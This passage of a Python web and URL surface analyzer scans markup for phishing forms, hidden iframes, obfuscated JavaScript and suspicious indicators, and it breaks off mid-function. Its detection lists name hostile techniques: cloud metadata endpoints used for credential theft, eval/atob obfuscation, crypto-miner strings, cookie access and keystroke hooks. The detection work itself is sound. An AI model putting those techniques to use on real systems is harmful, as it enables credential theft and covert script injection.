"""web_url_surface_analyzer.py -- Pure Python URL lexical/structural & HTTP/TLS surface analyzer.

Zero-dependency stdlib-only analyzer for web/URL attack surfaces:
  * `analyze_url_lexical(url)` -- Detects IDN punycode (`xn--`), mixed-script
    homographs, raw IP hosts, `@` credential-trick userinfo, suspicious redirect
    parameters, base64 blobs, and `data:` / `javascript:` URI payloads.
  * `analyze_http_response(headers, body_html, *, url="", tls_info=None)` --
    Pure offline detector for missing CSP/HSTS, wildcard CORS with credentials,
    external-origin password `<form>` harvesters, hidden zero-size `<iframe>`,
    obfuscated JS / crypto-miner stratum, and self-signed/expired TLS certs.
  * `discover_web_tools()` -- Optional generic binary discovery for `httpx` and
    `nuclei` (`REWB_HTTPX_BIN`/`REWB_NUCLEI_BIN` -> `%LOCALAPPDATA%/tool-graph/bin/`
    -> `PATH`), gracefully skipped when absent.
  * `inspect_url(url, *, live_fetch=False, ...)` -- End-to-end surface report
    with optional bounded read-only HTTP/TLS inspection (`live_fetch=False` by
    default; zero network I/O in `--self-check`).

Pure Python stdlib only, zero hand-tuned weights, strictly read-only.

CLI:
    python web_url_surface_analyzer.py https://example.com
    python web_url_surface_analyzer.py https://example.com --live --compact
    python web_url_surface_analyzer.py --self-check
"""
from __future__ import annotations

import argparse
import base64
import datetime as _dt
import html as _html
import http.client
import ipaddress
import json
import logging
import os
import re
import shutil
import socket
import ssl
import subprocess
import tempfile
import time
import unicodedata
from collections.abc import Mapping
from pathlib import Path
from typing import Annotated, Any
from urllib.parse import parse_qs, unquote, urlsplit

import tools_re
from models import FindingsDoc, dicts_to_findings
from typed_graph import REG, Domain

SCHEMA_VERSION = "rewb.web_url_surface.v1"

_MAX_LIVE_TIMEOUT_S = 15.0
_DEFAULT_MAX_BYTES = 262_144

_REDIRECT_PARAM_KEYS = frozenset({
    "redirect",
    "redirect_uri",
    "redirect_url",
    "redir",
    "next",
    "url",
    "goto",
    "return",
    "return_url",
    "dest",
    "destination",
    "continue",
    "target",
})

_B64_BLOB_RE = re.compile(r"(?:^|[=,&/?#])([A-Za-z0-9+/_-]{32,}={0,2})(?:$|[&/#])")
_FORM_RE = re.compile(r"<form\b([^>]*)>(.*?)</form>", re.IGNORECASE | re.DOTALL)
_ATTR_ACTION_RE = re.compile(r"""\baction\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))""", re.IGNORECASE)
_PASSWORD_INPUT_RE = re.compile(
    r"""<input\b[^>]*\btype\s*=\s*(?:"password"|'password'|password\b)""",
    re.IGNORECASE,
)
_IFRAME_RE = re.compile(r"<iframe\b([^>]*)>", re.IGNORECASE)
_HIDDEN_IFRAME_RE = re.compile(
    r"""(?:\b(?:width|height)\s*=\s*["']?0(?:px)?["']?\b|display\s*:\s*none|visibility\s*:\s*hidden|opacity\s*:\s*0(?:\D|$))""",
    re.IGNORECASE,
)
_OBF_JS_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("eval_atob", re.compile(r"\beval\s*\(\s*(?:window\.)?atob\s*\(", re.IGNORECASE)),
    ("document_write_unescape", re.compile(r"document\.write\s*\(\s*unescape\s*\(", re.IGNORECASE)),
    ("function_atob", re.compile(r"\bFunction\s*\([^)]*atob\s*\(", re.IGNORECASE)),
    ("eval_fromcharcode", re.compile(r"\beval\s*\([^)]*String\.fromCharCode\s*\(", re.IGNORECASE)),
    ("stratum_miner", re.compile(r"(?:stratum\+tcp://|stratum\+ssl://|coinhive\.min\.js|cryptonight|xmrig)", re.IGNORECASE)),
)

# ---------------------------------------------------------------------------
# Offline HTML / JS / SVG / JSON surface + IOC extraction (bounded, read-only)
# ---------------------------------------------------------------------------

_MAX_MARKUP_SCAN_CHARS = 1_000_000
_MAX_IOC_ITEMS = 256
_MAX_SRCDOC_DEPTH = 2
_MAX_JSON_DEPTH = 10
_MAX_JSON_STRINGS = 400
_MAX_TAGS_SCANNED = 4000
_MAX_EVIDENCE = 16
_MAX_ATTR_CHARS = 4096
_MAX_DATA_URI_CHARS = 24000

_SUSPICIOUS_TLDS = frozenset({
    "tk", "ml", "ga", "cf", "gq", "top", "xyz", "icu", "buzz", "click", "onion",
    "zip", "mov", "rest", "country", "stream", "download", "racing", "win", "bid",
    "loan", "work", "date", "party", "trade", "review", "faith", "science",
    "cricket", "kim", "men", "gdn", "link", "pw", "cc", "sx", "su", "ws",
})
_METADATA_IPS = frozenset({"169.254.169.254", "169.254.170.2", "100.100.100.200", "fd00:ec2::254"})
_METADATA_HOSTS = frozenset({
    "metadata.google.internal",
    "metadata.goog",
    "instance-data",
    "instance-data.ec2.internal",
})
_FILE_LIKE_TLDS = frozenset({
    "ai", "apk", "bin", "cc", "cfg", "ckpt", "cpp", "crx", "csv", "db", "deb", "dll",
    "doc", "docm", "docx", "dylib", "elf", "eml", "env", "evm", "evtx", "exe", "fw",
    "gif", "go", "gz", "html", "htm", "img", "ini", "jar", "jpg", "jpeg", "js", "json",
    "jsonl", "lnk", "lua", "md", "mht", "mhtml", "ml", "msi", "nupkg", "onnx", "pcap",
    "pcapng", "pdf", "php", "pkl", "pl", "pm", "png", "pptx", "ps1", "pt", "pth", "py",
    "rb", "rom", "rs", "rtf", "safetensors", "sarif", "sh", "so", "sol", "sql",
    "sqlite", "svg", "sys", "tar", "tf", "tgz", "toml", "ts", "tsv", "txt", "vsix",
    "vy", "wasm", "webp", "whl", "xapk", "xls", "xlsx", "xml", "xz", "yaml", "yml",
    "zip", "zst",
})

_DEFANG_HXXP_RE = re.compile(r"(?i)\bhxxps\b")
_DEFANG_HXXP_ONLY_RE = re.compile(r"(?i)\bhxxp\b")
_DEFANG_SCHEME_SEP_RE = re.compile(r"(?:\[|\(|\{)\s*://\s*(?:\]|\)|\})")
_DEFANG_DOT_WORD_RE = re.compile(r"(?i)(?:\[|\(|\{)\s*dot\s*(?:\]|\)|\})")
_DEFANG_DOT_RE = re.compile(r"(?:\[|\(|\{)\s*\.\s*(?:\]|\)|\})")
_DEFANG_AT_RE = re.compile(r"(?:\[|\(|\{)\s*@\s*(?:\]|\)|\})")
_DEFANG_COLON_RE = re.compile(r"(?:\[|\(|\{)\s*:\s*(?:\]|\)|\})")

_URL_IOC_RE = re.compile(r"\b(?:https?|ftp)://[^\s\"'<>`\\]{1,2048}", re.IGNORECASE)
_DOMAIN_IOC_RE = re.compile(
    r"(?<![\w.@-])(?:[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?\.)+"
    r"(?:[A-Za-z]{2,63}|xn--[A-Za-z0-9-]{2,59})(?![A-Za-z0-9-])",
    re.IGNORECASE,
)
_IPV4_IOC_RE = re.compile(
    r"(?<![\w.])(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)"
    r"(?:\.(?:25[0-5]|2[0-4]\d|1\d\d|[1-9]?\d)){3}(?![\w.])"
)
_IPV6_IOC_RE = re.compile(
    r"(?<![0-9A-Za-z:])(?:[0-9A-Fa-f]{0,4}:){2,7}[0-9A-Fa-f]{0,4}(?![0-9A-Za-z:])"
)

_TAG_RE = re.compile(r"<[A-Za-z][^<>]{0,8192}>")
_ATTR_RE = re.compile(
    r"""([:@A-Za-z_][\w:.-]{0,64})\s*=\s*(?:"([^"]{0,4096})"|'([^']{0,4096})'|([^\s>]{0,4096}))"""
)
_TAG_NAME_RE = re.compile(r"^<\s*([A-Za-z][\w:-]*)")
_SCRIPT_PAIR_RE = re.compile(r"<script\b([^>]*)>(.*?)</script\s*>", re.IGNORECASE | re.DOTALL)
_SRCDOC_RE = re.compile(
    r"""<iframe\b([^>]{0,8192}?)\bsrcdoc\s*=\s*(?:"([^"]{0,100000})"|'([^']{0,100000})')""",
    re.IGNORECASE | re.DOTALL,
)
_DATA_URI_ATTR_RE = re.compile(
    r"""\b(?:href|src|action|formaction|xlink:href|data|poster|background)\s*=\s*"""
    r"""(?:"\s*(data:[^"]{1,24000})"|'\s*(data:[^']{1,24000})'|(data:[^\s>]{1,24000}))""",
    re.IGNORECASE,
)
_DATA_URI_CSS_RE = re.compile(r"""url\(\s*['"]?(data:[^'")]{1,24000})""", re.IGNORECASE)
_JS_URI_ATTR_RE = re.compile(
    r"""\b(?:href|src|action|formaction|xlink:href|data)\s*=\s*"""
    r"""(?:"\s*(javascript:[^"]{0,4096})"|'\s*(javascript:[^']{0,4096})'|(javascript:[^\s>]{0,4096}))""",
    re.IGNORECASE,
)
_META_TAG_RE = re.compile(r"<meta\b([^>]{0,4096})>", re.IGNORECASE)
_FORM_ACTION_RE = re.compile(
    r"""\b(?:action|formaction)\s*=\s*(?:"([^"]{0,2048})"|'([^']{0,2048})'|([^\s>]{0,2048}))""",
    re.IGNORECASE,
)
_FORM_METHOD_RE = re.compile(r"""\bmethod\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))""", re.IGNORECASE)
_INPUT_TYPE_RE = re.compile(r"""<input\b[^>]*\btype\s*=\s*["']?([A-Za-z-]+)""", re.IGNORECASE)
_REFRESH_URL_RE = re.compile(r"""url\s*=\s*['"]?([^'";\s]+)""", re.IGNORECASE)
_JS_REDIRECT_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("location_assign", re.compile(r"""(?:window\.|document\.)?location(?:\.href)?\s*=\s*["']([^"']+)["']""", re.IGNORECASE)),
    ("location_call", re.compile(r"""location\.(?:replace|assign)\s*\(\s*["']([^"']+)["']""", re.IGNORECASE)),
    ("window_open", re.compile(r"""window\.open\s*\(\s*["']([^"']+)["']""", re.IGNORECASE)),
)
_JS_SINK_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("eval", re.compile(r"\beval\s*\(", re.IGNORECASE)),
    ("function_constructor", re.compile(r"\b(?:new\s+)?Function\s*\(", re.IGNORECASE)),
    ("document_write", re.compile(r"\bdocument\.write(?:ln)?\s*\(", re.IGNORECASE)),
    ("inner_html", re.compile(r"\.(?:innerHTML|outerHTML)\s*=", re.IGNORECASE)),
    ("timer_string", re.compile(r"\bset(?:Timeout|Interval)\s*\(\s*['\"]", re.IGNORECASE)),
    ("atob_decode", re.compile(r"\batob\s*\(", re.IGNORECASE)),
    ("from_char_code", re.compile(r"\bString\.fromCharCode\s*\(", re.IGNORECASE)),
    ("unescape", re.compile(r"\bunescape\s*\(", re.IGNORECASE)),
    ("script_element_injection", re.compile(r"""createElement\s*\(\s*['"]script['"]""", re.IGNORECASE)),
    ("cookie_access", re.compile(r"\bdocument\.cookie\b", re.IGNORECASE)),
    ("key_event_hook", re.compile(r"""addEventListener\s*\(\s*['"](?:keydown|keypress|keyup)['"]""", re.IGNORECASE)),
)
_JS_OBF_ESCAPE_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("hex_escape_chain", re.compile(r"(?:\\x[0-9A-Fa-f]{2}){4,}")),
    ("unicode_escape_chain", re.compile(r"(?:\\u[0-9A-Fa-f]{4}){3,}")),
    ("percent_u_escape", re.compile(r"(?:%u[0-9A-Fa-f]{4}){3,}")),
    ("long_base64_atob", re.compile(r"atob\s*\(\s*['\"][A-Za-z0-9+/=_-]{32,}['\"]\s*\)", re.IGNORECASE)),
    ("charcode_loop", re.compile(r"charCodeAt\s*\([^)]*\)[^;]{0,120}fromCharCode", re.IGNORECASE)),
)
_JSON_ACTIVE_STR_RE = re.compile(
    r"""(?:<\s*script\b|\bon[a-z]{3,20}\s*=|javascript:|data:\s*(?:text/html|image/svg\+xml|application/javascript|text/javascript)|vbscript:|\beval\s*\(|\bFunction\s*\()""",
    re.IGNORECASE,
)


def refang_ioc_text(text: str) -> str:
    """Bounded refang of common defensive indicator notation (`hxxp`, `[.]`, `[:]`, `[at]`)."""
    if not isinstance(text, str):
        return ""
    s = text[:_MAX_MARKUP_SCAN_CHARS]
    s = _DEFANG_HXXP_RE.sub("https", s)
    s = _DEFANG_HXXP_ONLY_RE.sub("http", s)
    s = _DEFANG_SCHEME_SEP_RE.sub("://", s)
    s = _DEFANG_DOT_WORD_RE.sub(".", s)
    s = _DEFANG_DOT_RE.sub(".", s)
    s = _DEFANG_AT_RE.sub("@", s)
    s = _DEFANG_COLON_RE.sub(":", s)
    s = s.replace("[at]", "@").replace("(at)", "@").replace("{at}", "@")
    return s.replace("\u3002", ".")


def _canonical_ip(value: str) -> str:
    try:
        obj = ipaddress.ip_address(value.strip().strip("[]"))
    except ValueError:
        return ""
    if isinstance(obj, ipaddress.IPv6Address) and obj.ipv4_mapped is not None:
        return str(obj.ipv4_mapped)
    return str(obj)


def _is_metadata_target(value: str, *, is_ip: bool = False) -> bool:
    low = value.strip().lower().rstrip(".")
    if is_ip:
        canon = _canonical_ip(low)
        return bool(canon and canon in _METADATA_IPS)
    return low in _METADATA_HOSTS


def _decode_punycode_label(label: str) -> str:
    if not label.lower().startswith("xn--"):
        return label
    try:
        return label.encode("ascii").decode("idna")
    except (UnicodeError, ValueError):
        return label


def _host_scripts(host: str) -> list[str]:
    scripts: set[str] = set()
    for ch in host:
        sc = _char_script(ch)
        if sc is not None:
            scripts.add(sc)
    return sorted(scripts)


def _resolve_url_host(value: str) -> str:
    raw = refang_ioc_text(value or "").strip()
    if raw.startswith("//"):
        raw = f"https:{raw}"
    try:
        return (urlsplit(raw).hostname or "").strip(".").lower()
    except ValueError:
        return ""


def _clean_ioc_url(value: str) -> str:
    return value.strip().rstrip(".,;:!?)]}'\"`>")


def extract_web_iocs(text: str, *, max_items: int = _MAX_IOC_ITEMS) -> dict[str, Any]:
    """Bounded offline IOC extraction from raw or defanged markup/JS/JSON text."""
    cap = max(1, min(int(max_items) if isinstance(max_items, int) else _MAX_IOC_ITEMS, 1024))
    raw = text if isinstance(text, str) else ""
    truncated = len(raw) > _MAX_MARKUP_SCAN_CHARS
    raw = raw[:_MAX_MARKUP_SCAN_CHARS]
    refanged = refang_ioc_text(raw)
    defanged = refanged != raw

    urls: set[str] = set()
    domains: set[str] = set()
    ipv4s: set[str] = set()
    ipv6s: set[str] = set()

    for m in _URL_IOC_RE.finditer(refanged):
        url = _clean_ioc_url(m.group(0))
        if not url:
            continue
        urls.add(url)
        host = _resolve_url_host(url)
        if host and "." in host and all(ch.isprintable() for ch in host) and not _is_ip_literal(host)[0]:
            domains.add(host.lower())
        if len(urls) >= cap:
            break

    for m in _DOMAIN_IOC_RE.finditer(refanged):
        cand = m.group(0).lower().strip(".")
        labels = cand.split(".")
        tld = labels[-1] if labels else ""
        if len(labels) >= 2 and tld and tld not in _FILE_LIKE_TLDS:
            domains.add(cand)
            if len(domains) >= cap:
                break

    for m in _IPV4_IOC_RE.finditer(refanged):
        canon = _canonical_ip(m.group(0))
        if canon and "." in canon:
            ipv4s.add(canon)
            if len(ipv4s) >= cap:
                break

    for m in _IPV6_IOC_RE.finditer(refanged):
        cand = m.group(0).strip(":")
        if ":" not in cand:
            continue
        canon = _canonical_ip(cand)
        if canon and ":" in canon:
            ipv6s.add(canon)
            if len(ipv6s) >= cap:
                break

    metadata_ips = sorted(ip for ip in (ipv4s | ipv6s) if _is_metadata_target(ip, is_ip=True))
    metadata_hosts = sorted(d for d in domains if _is_metadata_target(d))
    metadata_targets = sorted(set(metadata_ips) | set(metadata_hosts))

    suspicious_tld_domains: set[str] = set()
    punycode_domains: set[str] = set()
    homoglyph_domains: set[str] = set()
    for dom in domains:
        labels = [lbl for lbl in dom.split(".") if lbl]
        tld = labels[-1] if labels else ""
        if tld in _SUSPICIOUS_TLDS:
            suspicious_tld_domains.add(dom)
        puny = [lbl for lbl in labels if lbl.lower().startswith("xn--")]
        decoded = ".".join(_decode_punycode_label(lbl) for lbl in labels)
        scripts = sorted(set(_host_scripts(dom)) | set(_host_scripts(decoded)))
        if puny:
            punycode_domains.add(dom)
        if puny or (len(scripts) > 1 and "LATIN" in scripts):
            homoglyph_domains.add(dom)

    all_ips = sorted(ipv4s | ipv6s, key=lambda x: (":" in x, x))
    result: dict[str, Any] = {
        "urls": sorted(urls),
        "domains": sorted(domains),
        "ipv4": sorted(ipv4s),
        "ipv6": sorted(ipv6s),
        "ips": sorted(all_ips),
        "metadata_targets": metadata_targets,
        "metadata_ips": metadata_ips,
        "metadata_hosts": metadata_hosts,
        "suspicious_tld_domains": sorted(suspicious_tld_domains),
        "punycode_domains": sorted(punycode_domains),
        "homoglyph_domains": sorted(homoglyph_domains),
        "defanged": defanged,
        "truncated": truncated,
        "counts": {
            "urls": len(urls),
            "domains": len(domains),
            "ips": len(all_ips),
            "metadata_targets": len(metadata_targets),
            "suspicious_tld_domains": len(suspicious_tld_domains),
            "homoglyph_domains": len(homoglyph_domains),
        },
    }
    result["iocs"] = {
        "urls": result["urls"],
        "domains": result["domains"],
        "ipv4": result["ipv4"],
        "ipv6": result["ipv6"],
        "ips": result["ips"],
        "metadata_targets": result["metadata_targets"],
        "suspicious_tld_domains": result["suspicious_tld_domains"],
        "punycode_domains": result["punycode_domains"],
        "homoglyph_domains": result["homoglyph_domains"],
    }
    return result


def _ioc_findings(iocs: dict[str, Any], *, source_url: str = "") -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    if not isinstance(iocs, dict):
        return findings
    metadata = iocs.get("metadata_targets") or []
    if metadata:
        findings.append(
            _finding(
                "web.ioc.metadata_service_endpoint",
                "high",
                f"Cloud instance metadata endpoint referenced: {', '.join(metadata[:5])}",
                mitre="T1552.005",
                evidence={"url": source_url, "metadata_targets": metadata[:10]},
            )
        )
    homoglyph = iocs.get("homoglyph_domains") or []
    puny = iocs.get("punycode_domains") or []
    if homoglyph or puny:
        findings.append(
            _finding(
                "web.ioc.homoglyph_or_punycode_domain",
                "high",
                f"IDN/homoglyph domain indicator(s) present: {', '.join((homoglyph or puny)[:5])}",
                mitre="T1566.002",
                evidence={
                    "url": source_url,
                    "homoglyph_domains": homoglyph[:10],
                    "punycode_domains": puny[:10],
                },
            )
        )
    sus = iocs.get("suspicious_tld_domains") or []
    if sus:
        findings.append(
            _finding(
                "web.ioc.suspicious_tld_domain",
                "medium",
                f"Domain(s) use high-abuse/suspicious TLD: {', '.join(sus[:5])}",
                mitre="T1583.001",
                evidence={"url": source_url, "domains": sus[:10]},
            )
        )
    if iocs.get("defanged") and (iocs.get("urls") or iocs.get("domains") or iocs.get("ips")):
        findings.append(
            _finding(
                "web.ioc.defanged_indicators",
                "medium",
                "Defanged indicator notation was present and normalized for analysis",
                evidence={
                    "url": source_url,
                    "counts": iocs.get("counts") or {},
                    "urls": (iocs.get("urls") or [])[:5],
                },
            )
        )
    return findings


def analyze_js_surface(js_text: str) -> dict[str, Any]:
    """Bounded offline analysis of raw/embedded JavaScript surface."""
    raw = js_text if isinstance(js_text, str) else ""
    truncated = len(raw) > _MAX_MARKUP_SCAN_CHARS
    js = raw[:_MAX_MARKUP_SCAN_CHARS]
    indicators: list[str] = []
    sinks: list[str] = []
    for label, pat in _JS_SINK_PATTERNS:
        if pat.search(js):
            sinks.append(label)
            indicators.append(f"js_sink:{label}")
    obf: list[str] = []
    for label, pat in _JS_OBF_ESCAPE_PATTERNS:
        if pat.search(js):
            obf.append(label)
            indicators.append(f"js_obf:{label}")
    redirects: list[str] = []
    for _label, pat in _JS_REDIRECT_PATTERNS:
        for m in pat.finditer(js):
            target = (m.group(1) or "").strip()
            if target:
                redirects.append(target[:200])
                if len(redirects) >= _MAX_EVIDENCE:
                    break
        if len(redirects) >= _MAX_EVIDENCE:
            break
    endpoints: list[str] = []
    for m in _HIDDEN_JS_ENDPOINT_RE.finditer(js):
        ep = next((g for g in m.groups() if g is not None), "").strip()
        if ep:
            endpoints.append(ep[:200])
            if len(endpoints) >= _MAX_EVIDENCE:
                break
    iocs = extract_web_iocs(js)
    return {
        "indicators": sorted(set(indicators)),
        "sinks": sorted(set(sinks)),
        "obfuscation": sorted(set(obf)),
        "redirects": sorted(set(redirects))[:_MAX_EVIDENCE],
        "endpoints": sorted(set(endpoints))[:_MAX_EVIDENCE],
        "iocs": iocs,
        "truncated": truncated,
    }


def _parse_tag_attrs(tag: str) -> dict[str, str]:
    attrs: dict[str, str] = {}
    for m in _ATTR_RE.finditer(tag):
        key = m.group(1).strip().lower()
        val = next((g for g in m.groups()[1:] if g is not None), "")
        if key and key not in attrs:
            attrs[key] = val[: _MAX_ATTR_CHARS]
    return attrs


def _collect_json_strings(obj: Any, out: list[str], depth: int = 0) -> None:
    if depth > _MAX_JSON_DEPTH or len(out) >= _MAX_JSON_STRINGS:
        return
    if isinstance(obj, str):
        if len(obj) <= 20000:
            out.append(obj)
    elif isinstance(obj, dict):
        for key, val in obj.items():
            if isinstance(key, str) and len(key) <= 128:
                out.append(key)
            _collect_json_strings(val, out, depth + 1)
            if len(out) >= _MAX_JSON_STRINGS:
                return
    elif isinstance(obj, list):
        for item in obj:
            _collect_json_strings(item, out, depth + 1)
            if len(out) >= _MAX_JSON_STRINGS:
                return


def _looks_like_json(text: str) -> tuple[bool, Any]:
    stripped = text.lstrip()
    if not stripped or stripped[0] not in "{[":
        return False, None
    try:
        parsed = json.loads(text[:500_000])
    except (json.JSONDecodeError, ValueError, RecursionError):
        return False, None
    return True, parsed


def _decode_data_uri(uri: str) -> tuple[str, str, bool]:
    raw = uri.strip()[5:] if uri.strip().lower().startswith("data:") else uri.strip()
    meta, sep, payload = raw.partition(",")
    if not sep:
        return meta.split(";")[0].lower(), "", False
    mime = (meta.split(";")[0] or "text/plain").strip().lower()
    is_b64 = any(part.strip().lower() == "base64" for part in meta.split(";")[1:])
    decoded = ""
    if is_b64:
        cleaned = re.sub(r"\s+", "", payload[: _MAX_DATA_URI_CHARS])
        cleaned = cleaned[: (len(cleaned) // 4) * 4]
        try:
            raw_bytes = base64.b64decode(cleaned, validate=False)
            decoded = raw_bytes[:65536].decode("utf-8", errors="replace")
        except (ValueError, TypeError):
            decoded = ""
    else:
        decoded = unquote(payload[:_MAX_DATA_URI_CHARS])[:65536]
    return mime, decoded, is_b64


def _looks_like_js(text: str) -> bool:
    probe = text[:20000]
    if not probe.strip() or probe.lstrip().startswith("<"):
        return False
    tokens = ("function ", "=>", "var ", "let ", "const ", "fetch(", "eval(", "document.", "window.", "atob(", "new Function")
    return any(tok in probe for tok in tokens)


def _truncate_items(items: list[str], limit: int = _MAX_EVIDENCE) -> list[str]:
    return items[:limit]


def analyze_html_surface(html: str, *, url: str = "", headers: Mapping[str, str] | None = None) -> dict[str, Any]:
    """Bounded offline HTML/JS/SVG/JSON surface analyzer for raw markup or embedded content."""
    return _analyze_markup_surface(html, url=url, headers=headers, depth=0)


def _analyze_markup_surface(
    html: str,
    *,
    url: str = "",
    headers: Mapping[str, str] | None = None,
    depth: int = 0,
) -> dict[str, Any]:
    raw = html if isinstance(html, str) else ""
    truncated = len(raw) > _MAX_MARKUP_SCAN_CHARS
    doc = raw[:_MAX_MARKUP_SCAN_CHARS]
    page_host = _origin_host(url) if url else ""
    norm_headers = {
        str(k).strip().lower(): str(v).strip()
        for k, v in (headers or {}).items()
    } if isinstance(headers, Mapping) else {}

    indicators: set[str] = set()
    evidence: dict[str, Any] = {"url": url, "truncated": truncated or bool(raw is not html)}
    findings: list[dict[str, Any]] = []

    def _add(items: list[str], value: str, limit: int = _MAX_EVIDENCE) -> None:
        if value and len(items) < limit:
            items.append(value)

    # --- tags: inline handlers, javascript: URIs, data: URIs, meta refresh ---
    inline_handlers: list[str] = []
    js_uri_targets: list[str] = []
    data_uri_values: list[str] = []
    meta_refresh_targets: list[str] = []
    tags_scanned = 0
    for tags_scanned, tm in enumerate(_TAG_RE.finditer(doc), start=1):
        if tags_scanned > _MAX_TAGS_SCANNED:
            truncated = True
            break
        tag = tm.group(0)
        attrs = _parse_tag_attrs(tag)
        for key, val in attrs.items():
            if key.startswith("on") and len(key) > 2 and val.strip():
                indicators.add("inline_event_handler")
                _add(inline_handlers, f"{key}={val.strip()[:120]}")
        name_m = _TAG_NAME_RE.match(tag)
        tname = (name_m.group(1) if name_m else "").lower()
        if tname == "meta":
            http_equiv = (attrs.get("http-equiv") or "").lower()
            content = attrs.get("content") or ""
            if http_equiv == "refresh" and content:
                refresh_target = ""
                um = _REFRESH_URL_RE.search(content)
                if um:
                    refresh_target = um.group(1).strip()
                elif ";" in content:
                    refresh_target = content.split(";", 1)[1].strip()
                if refresh_target:
                    meta_refresh_targets.append(refresh_target[:200])
                    indicators.add("meta_refresh_redirect")

    for m in _JS_URI_ATTR_RE.finditer(doc):
        val = next((g for g in m.groups() if g is not None), "").strip()
        if val:
            js_uri_targets.append(val[:200])
            indicators.add("javascript_uri")
    for m in _DATA_URI_ATTR_RE.finditer(doc):
        val = next((g for g in m.groups() if g is not None), "").strip()
        if val:
            data_uri_values.append(val[:_MAX_DATA_URI_CHARS])
    for m in _DATA_URI_CSS_RE.finditer(doc):
        data_uri_values.append(m.group(1)[:_MAX_DATA_URI_CHARS])

    active_data_uris: list[dict[str, str]] = []
    data_uri_mimes: list[str] = []
    for uri in data_uri_values[:_MAX_EVIDENCE]:
        mime, decoded, _is_b64 = _decode_data_uri(uri)
        data_uri_mimes.append(mime or "text/plain")
        sample = decoded[:20000]
        active = (
            mime in {"text/html", "application/xhtml+xml", "image/svg+xml", "application/javascript",
                     "text/javascript", "application/ecmascript", "text/ecmascript"}
            or bool(_JSON_ACTIVE_STR_RE.search(sample))
        )
        if active:
            indicators.add("data_uri_active")
            active_data_uris.append({"mime": mime or "text/plain", "decoded_bytes": len(decoded), "active": "true"})
        else:
            indicators.add("data_uri")
    if data_uri_values:
        evidence["data_uri_count"] = len(data_uri_values)
        evidence["data_uri_mimes"] = sorted(set(data_uri_mimes))[:10]
    if active_data_uris:
        findings.append(
            _finding(
                "web.html.data_uri_active_content",
                "high",
                f"Active content embedded in data: URI(s): {', '.join(sorted({d['mime'] for d in active_data_uris}))}",
                mitre="T1027",
                evidence={"url": url, "data_uris": active_data_uris[:10], "count": len(data_uri_values)},
            )
        )
    elif data_uri_values:
        findings.append(
            _finding(
                "web.html.data_uri_surface",
                "medium",
                f"Data URI(s) embedded in active attributes: {', '.join(sorted(set(data_uri_mimes))[:5])}",
                evidence={"url": url, "mimes": sorted(set(data_uri_mimes))[:10], "count": len(data_uri_values)},
            )
        )
    if js_uri_targets:
        findings.append(
            _finding(
                "web.html.javascript_uri_sink",
                "high",
                "javascript: URI(s) used in active element attributes",
                mitre="T1059.007",
                evidence={"url": url, "targets": _truncate_items(js_uri_targets)},
            )
        )

    # --- script blocks: external src, inline JS sinks, JSON blocks ---
    external_scripts: list[str] = []
    external_script_origins: list[str] = []
    script_dangerous_src: list[str] = []
    js_sources: list[str] = []
    json_blocks: list[str] = []
    script_count = 0
    for sm in _SCRIPT_PAIR_RE.finditer(doc):
        script_count += 1
        if script_count > 1000:
            truncated = True
            break
        sattrs = _parse_tag_attrs(sm.group(1))
        body = sm.group(2)
        stype = (sattrs.get("type") or "").strip().lower()
        src = (sattrs.get("src") or "").strip()
        if src:
            src_low = src.lower()
            if src_low.startswith(("data:", "blob:", "javascript:", "vbscript:")):
                indicators.add("script_dangerous_src")
                _add(script_dangerous_src, src[:160])
            else:
                host = _resolve_url_host(src)
                is_external = bool(host and (not page_host or host != page_host))
                if is_external:
                    indicators.add("external_script")
                    _add(external_scripts, src[:200])
                    _add(external_script_origins, host)
                    if _is_ip_literal(host)[0] or _is_metadata_target(host) or host.split(".")[-1] in _SUSPICIOUS_TLDS:
                        indicators.add("external_script_suspicious_origin")
                if src_low.startswith("http://") and page_host:
                    indicators.add("mixed_content_script")
                    _add(external_scripts, src[:200])
                    _add(external_script_origins, host or "http")
        if stype in {"application/json", "application/ld+json", "importmap", "speculationrules"} or (
            not src and body.lstrip().startswith(("{", "[")) and stype in {"", "text/json"}
        ):
            if body:
                json_blocks.append(body)
            continue
        if not src and body.strip():
            js_sources.append(body)

    # script tags without a closing pair (or self-closing) still carrying src
    for tm in _TAG_RE.finditer(doc):
        tag = tm.group(0)
        name_m = _TAG_NAME_RE.match(tag)
        if not name_m or name_m.group(1).lower() != "script":
            continue
        attrs = _parse_tag_attrs(tag)
        if "src" not in attrs:
            continue
        src = (attrs.get("src") or "").strip()
        if src and src not in external_scripts and not src.lower().startswith(("data:", "blob:", "javascript:", "vbscript:")):
            host = _resolve_url_host(src)
            if host and (not page_host or host != page_host):
                indicators.add("external_script")
                _add(external_scripts, src[:200])
                _add(external_script_origins, host)

    if external_scripts:
        sev = "high" if ({"external_script_suspicious_origin", "mixed_content_script"} & indicators) else "medium"
        findings.append(
            _finding(
                "web.html.external_script_surface",
                sev,
                f"Page loads {len(external_scripts)} external script source(s) from {', '.join(sorted(set(external_script_origins))[:5])}",
                mitre="T1059.007",
                evidence={
                    "url": url,
                    "scripts": _truncate_items(external_scripts, 12),
                    "origins": sorted(set(external_script_origins))[:12],
                },
            )
        )
    if script_dangerous_src:
        findings.append(
            _finding(
                "web.html.dangerous_script_source",
                "high",
                "Script element loads data:/blob:/javascript: URI source",
                mitre="T1059.007",
                evidence={"url": url, "sources": _truncate_items(script_dangerous_src, 12)},
            )
        )

    # --- forms: external action, password GET, javascript action, external formaction ---
    forms_total = 0
    suspicious_forms: list[dict[str, str]] = []
    form_actions: list[str] = []
    for fm in _FORM_RE.finditer(doc):
        forms_total += 1
        if forms_total > 500:
            truncated = True
            break
        attrs_text = fm.group(1)
        action = ""
        action_m = _ATTR_ACTION_RE.search(attrs_text)
        if action_m:
            action = next((g for g in action_m.groups() if g is not None), "").strip()
        method_m = _FORM_METHOD_RE.search(attrs_text)
        method = (next((g for g in method_m.groups() if g is not None), "") if method_m else "get").strip().lower() or "get"
        inner = fm.group(2)
        has_password = bool(_PASSWORD_INPUT_RE.search(inner))
        flags: list[str] = []
        if action:
            form_actions.append(action[:200])
            low = action.lower()
            if low.startswith(("javascript:", "data:", "vbscript:")):
